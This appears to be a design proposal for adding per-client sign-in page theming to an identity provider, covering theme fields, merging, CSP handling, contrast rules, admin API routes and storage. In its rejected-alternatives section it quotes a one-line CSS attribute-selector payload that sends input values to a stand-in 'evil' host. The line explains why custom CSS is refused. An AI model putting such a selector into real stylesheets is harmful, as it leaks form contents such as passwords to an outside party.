## Why

Every page of the **server-rendered sign-in flow** looks the same today, whichever application sent the
user there. "Server-rendered" means the HTML is produced by the Go binary itself from the templates in
`backend/internal/web/templates/` (`login.html`, `mfa.html`, `logout.html`, `forgot.html`, `reset.html`,
`notice.html`, all wrapped by `layout.html`), not by one of the two Angular apps. These pages are:

| Page | Template | What it is |
|---|---|---|
| `/login` | `login.html` | username/email + password, and "Sign in with a passkey" |
| `/login/mfa` | `mfa.html` | the second-factor step after the password |
| `/logout`, `/oauth2/logout` | `logout.html` | "Sign out?" confirmation |
| `/password/forgot`, `/password/reset` | `forgot.html`, `reset.html` | password reset |
| any of the above, `/oauth2/authorize` | `notice.html` | one message and a button ("You have no access to CRM…", "Too many attempts…") |

All of them show the same header: the keyhole mark (a small blue square with a keyhole cut out, drawn in
CSS by `.brand-mark` in `backend/internal/web/static/idp.css`) and the word **PicoIDP**, a blue
`#0b5cad` button, and tab titles such as `Sign in · PicoIDP`.

An organisation that runs the idp wants the sign-in to look like *its* sign-in: its name, its logo, its
colour, maybe a photo behind the card. And when someone signs in to one particular application, for
example the client `crm` ("CRM" in `backend/scripts/seed/plan.go`), the page should be able to look like
that application. The shaping proposal `docs/proposals/login-theming/` settled the shape with the owner
on 2026-12-04; this change is **A1** of its split (`changes.html`): everything except the admin app's
pages, which follow in a separate change, `admin-theming-ui` (A2). After this change a theme can be
set through the admin API alone.

## What Changes

### A theme: six fields, all optional

A **theme** is a small record of how the sign-in pages look. It has three texts, one colour and two
images:

| Field | Replaces | Bounds |
|---|---|---|
| `wordmark` | "PicoIDP": in the header (when there is no logo), in every tab title (`Sign in · ACME`), and as the logo's alt text | ≤ 40 characters, one line, plain text |
| `heading` | "Sign in", the heading of `/login` only ("Sign in to ACME"); other pages keep their own headings | ≤ 80 characters, one line, plain text |
| `message` | nothing today: a short message on the sign-in card under the heading, "Use your company account." | ≤ 500 characters, newlines kept, plain text |
| `accent` | the blue `#0b5cad`: buttons, links, focus ring | `#rrggbb`, must leave white button text readable (contrast ≥ 4.5:1, see below) |
| `logo` | the keyhole mark and the word "PicoIDP" in the header | PNG, JPEG or WebP, ≤ 2 MiB uploaded, scaled down to fit 512×128 and re-encoded |
| `background` | the plain grey page background | PNG, JPEG or WebP, ≤ 2 MiB uploaded, scaled down to fit 2560×1600 and re-encoded as JPEG |

"Plain text" means exactly that: `<b>` in a heading is shown as the four characters `<b>`, never as
bold. No HTML, no Markdown. The proposal named the third text `text`; this change names it **`message`**,
as the owner's decision list does ("wordmark, heading, message"), and because `text` is also a column
*type* in every SQL dialect.

### One default theme, one theme per client, merged field by field

There is one **default theme** and at most one **client theme** per client. A page shows the merge of
the two: each field of the client's theme that is set wins, every empty field falls back to the
default's, and every field empty in both falls back to today's built-in look. There is no "explicitly
empty": a client can replace the default's message, not remove it (owner's decision).

The worked example of the proposal, which the dev seed reproduces (task 7.1):

```
default theme  wordmark "ACME", heading "Sign in to ACME", message "Use your company account.",
               accent #0b5cad, logo acme.png
theme of crm   heading "Sign in to Sales CRM", accent #c2410c, logo crm.png
```

| Request | What the page shows |
|---|---|
| `/login?return=/oauth2/authorize?client_id=crm&…` | crm.png, orange buttons, "Sign in to Sales CRM", "Use your company account.", tab "Sign in · ACME" |
| `/login?return=/profile/` (signing in to My profile) | acme.png, blue, "Sign in to ACME" |
| `/password/forgot` (no client known) | the default |
| `/login?return=/oauth2/authorize?client_id=nope&…` (unknown client) | the default |

### Which client a page belongs to

The pages already carry the client when there is one; this change reads it from where it already is
(details and every page in design.md Decision 4):

- `/login` and its re-renders: the **`return` parameter** (the page the browser goes back to after
  sign-in), when its path is `/oauth2/authorize`: then its `client_id` names the client;
- `/login/mfa`: the `return` stored in the **pending sign-in cookie** `__Host-idp_mfa` (the encrypted
  cookie that carries the half-finished sign-in between password and second factor), which the page
  opens anyway to know which factors to offer;
- `/oauth2/authorize`'s own notice pages: its `client_id`;
- `/oauth2/logout` (**RP-initiated logout**: an application, a "relying party", sends the browser to
  the idp to sign out): its `client_id`, or the client an `id_token_hint` (an ID token the application
  received earlier) was issued to, once the idp has verified the hint's signature.

The client is used only to pick a look, never trusted for anything else: a forged `client_id` merely
shows another client's public logo.

### How the look reaches the page without loosening the CSP

The pages are sent with a **Content-Security-Policy** (CSP), a response header that tells the browser
which sources a page may load anything from. Today's (`csp` in `backend/internal/web/web.go`):

```
default-src 'none'; style-src 'self'; img-src 'self'; font-src 'self'; base-uri 'none'; frame-ancestors 'none'
```

`style-src 'self'` allows stylesheets from the idp's own origin only and forbids inline `style`
attributes and `<style>` blocks. So the colour and the background image travel in a **stylesheet the idp
generates and serves itself**, `/theme/{key}.css`, linked after `idp.css`. The logo and the texts are
ordinary template output, escaped by `html/template`. The CSP does not change.

New public, unauthenticated endpoints, on both hosts:

- `GET /theme/{key}.css`: the merged theme's colours and background, as CSS custom properties;
- `GET /theme/{key}/logo`, `GET /theme/{key}/background`: the stored images.

`{key}` is `default` or a client's object id (its UUID, not its client id `crm`). Each URL on a page
carries `?v=` and a digest (a short fingerprint of the content), so a browser may cache it for a year
and still sees a change at once, because a change produces a new URL.

### Readability is enforced, not hoped for

White button text on the accent needs a **contrast ratio** of at least 4.5:1, the WCAG 2 threshold for
normal text. (The contrast ratio compares the perceived brightness of two colours, from 1:1 for the same
colour to 21:1 for black on white.) The admin API refuses an accent below that with 422 and the ratio in
the message (`#f59e0b` → "2.14:1; at least 4.5:1 is needed") instead of silently switching the button
text to black. In dark mode the accent stays the same; a background image gets a dark **scrim** (a
translucent black layer over the image) so the header stays legible.

### Admin API

```
GET   /api/theme                         the default theme              read on the root folder
PATCH /api/theme                         change its texts and accent    write on the root folder
PUT   /api/theme/logo                    upload (body: the image)       write on the root folder
DELETE /api/theme/logo                   remove                         write on the root folder
PUT|DELETE /api/theme/background         likewise

GET   /api/clients/{id}/theme            a client's own theme           read on the client
PATCH /api/clients/{id}/theme            change texts and accent        write on the client
PUT|DELETE /api/clients/{id}/theme/logo        upload, remove           write on the client
PUT|DELETE /api/clients/{id}/theme/background  upload, remove           write on the client
```

Every change is one audit event `theme.update`, naming the changed fields with old and new values, and
for an image its format, byte size and pixel size, never the image itself.

### Storage

One new table `settings` (migration `00014_settings.sql` in all three dialects), one row per **scope**
(the default, or one client), keyed by the client's id, or by the **nil UUID**
`00000000-0000-0000-0000-000000000000` for the default. The theme is the row's first group of columns.
The table is called `settings`, not `themes`, because the later proposal `docs/proposals/sign-in-policy/`
(§ 1) puts its per-client policy settings ("require MFA", "allow sign-up", …) into the same row: same
scopes, same "empty inherits", one lock and one deletion instead of two (design.md Decision 15). This
change adds only the theme columns.
Images live in the row, like avatars do in `avatars`, so the binary stays stateless (nothing on disk).
Deleting a client deletes its theme in the same transaction.

## Rejected alternatives

Every rejection of the shaping proposal that concerns this change (the rejected iframe preview belongs to
A2), plus the ones this change made while designing. Reasons in full in design.md.

- **Custom CSS.** An open-ended surface that breaks on every template change, and a stylesheet can read
  form contents out through attribute selectors (`input[value^="a"] { background: url(//evil/a) }`).
- **SVG logos.** SVG is a document format that can carry scripts and external references; cleaning it
  safely needs a sanitiser dependency of its own. Raster images only.
- **Named themes assigned to clients.** More flexible, but "one default, one per client" is what was
  asked; a client that should look like another copies four fields.
- **Per-folder themes.** Folders are about who administers what, not about how sign-in looks.
- **Images on disk.** A volume to back up and to share between replicas; the database already holds
  avatars.
- **Inline styles with a nonce.** A CSP nonce (a random value per response that whitelists one inline
  `<style>`) would loosen the policy for four values a served stylesheet carries just as well.
- **Theming the admin app, the profile app and the emails.** Out of scope; they can follow later on the
  same store.
- **Flipping button text to black for light accents.** Hides a poor choice instead of explaining it.
- Made here (design.md): a literal `'default'` key; reusing the root folder's id as the default's key;
  the client id (`crm`) in theme URLs; deriving the accent's shades in the generated CSS; refusing large
  images instead of scaling them; PNG for backgrounds; caching themes in memory; separate events per image;
  a higher or lower pixel cap; a `writable` flag in the API answer; `null` as a patch value; a darker tint
  instead of a separate text colour on it.

## Capabilities

### New Capabilities

- `theming`: what a theme is, its bounds and images, how a page picks and merges its theme, how the
  pages show it, the public theme files, and the audit of theme changes.

### Modified Capabilities

- `authentication`: MODIFIED "Page responses" (the CSP allows the idp's own stylesheets and images,
  plural; the theme stylesheet is one of them).
- `admin-api`: ADDED "Theme administration"; MODIFIED "Admin API conventions" (image uploads are the
  one non-JSON body) and "Operation permissions" (rows for themes).
- `directory`: MODIFIED "Delete" (deleting a client deletes its theme).
- `platform`: MODIFIED "Host routing" (the admin host serves the theme files too, because its own
  notice and sign-out pages use the default theme, and A2's preview loads the images there).

## Impact

- **Backend:**
  - `backend/migrations/{sqlite,postgres,mysql}/00014_settings.sql`;
  - `backend/internal/directory/`: `settings.go` (the `Settings` row, its read path, the theme writes,
    audit), `theme.go` (the theme's fields, validation, contrast),
    `image.go` (the image pipeline shared with `avatar.go`), `clients.go` (`DeleteClient` deletes the
    theme);
  - `backend/internal/web/`: `theme.go` (selection, merge, generated CSS, the three public endpoints),
    `admin_theme.go` (the admin API), `web.go` (`view.Theme`, `render`, `mountShared`), `oidc.go`
    (`rpLogout` passes the verified client), `mfa.go`, `templates/*.html`, `static/idp.css`;
- **Dev:** `backend/scripts/seed/plan.go` seeds the worked example.
- **Docs:** `deployment/README.md`, one bullet.
- **Dependencies:** none new. Scaling uses `golang.org/x/image/draw`, a package of the module
  `golang.org/x/image` already required for the WebP decoder.
- **One new table, no new setting.** New endpoints: the three public theme files and the twelve admin
  routes above, each needed by the feature itself.
- **Frontend:** nothing in this change (A2 adds the Settings page and the client Theming tab).
- **Ordering:** none against open changes; the four changes the split names as prerequisites are archived
  (`c105f50`).
